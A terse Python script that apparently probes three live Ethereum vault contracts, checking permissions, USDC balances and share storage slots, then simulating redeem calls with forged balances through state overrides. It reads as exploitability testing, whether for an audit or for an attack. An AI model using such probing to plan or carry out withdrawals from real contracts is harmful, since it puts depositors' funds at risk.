exec(open('nest.py').read().split("a=A['6330a14f']")[0])
US='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48';ER=int('52c63247e1f47db19d5ce0460030c497f067ca4cebf71ba98eeadabe20bace00',16);OUT={}
for w,v,sh in(('6330a14f',A['6330a14f'],'0x29bf22381a5811dec89dc7b46a5ce57ad02c0240'),('3aca44e0','0x2a8e1c2be9a2efcaec03cbc980b963ebc7dadcf7',A['3aca44e0']),('a6734a73','0x6cdd1459c691be8bb34f5f89543df410db989f67',A['a6734a73'])):
    x=mc([(v,cd('authority()')),(v,cd('share()')),(v,cd('asset()'))]);au=ad(x[0]);CC=lambda s:keccak(text='canCall(address,address,bytes4)')[:4]+encode(['address','address','bytes4'],[X,v,bytes.fromhex(s)])
    pot=int(call(US,cd('balanceOf(address)',sh))[0],16);op=call(au,CC('77a84317'))[0];sup=int(call(sh,cd('totalSupply()'))[0],16);print('==',w,v,'auth',au,'share ok',ad(x[1])==sh,'asset',ad(x[2]),'open',int(op,16) if op else op,'pot',pot/1e6,'supply',sup/1e6)
    sl=None
    for base in list(range(0,12))+[ER]:
        k='0x'+keccak(encode(['address','uint256'],[X,base])).hex();r,_=call(sh,cd('balanceOf(address)',X),{sh:{'stateDiff':{k:'0x'+f'{10**9:064x}'}}})
        if r and int(r,16)==10**9: sl=base;break
    for q in(1,int(pot*.9),int(pot*.97),int(pot*1.2)+1,10**8):
        bl='0x'+keccak(encode(['address','uint256'],[X,sl])).hex()
        for ab in(sl+1,):
            al='0x'+keccak(encode(['address','bytes32'],[v,keccak(encode(['address','uint256'],[X,ab]))])).hex()
            r,e=call(v,bytes.fromhex('77a84317')+encode(['uint256','address','address'],[q,X,X]),{sh:{'stateDiff':{bl:'0x'+f'{q:064x}',al:'0x'+f'{q:064x}'}}});print('  redeem',q/1e6,r and [int(r[2+64*i:66+64*i],16)/1e6 for i in range(2)],str(e)[:140] if e else '');OUT[w+str(q)]=(r,bl,al)
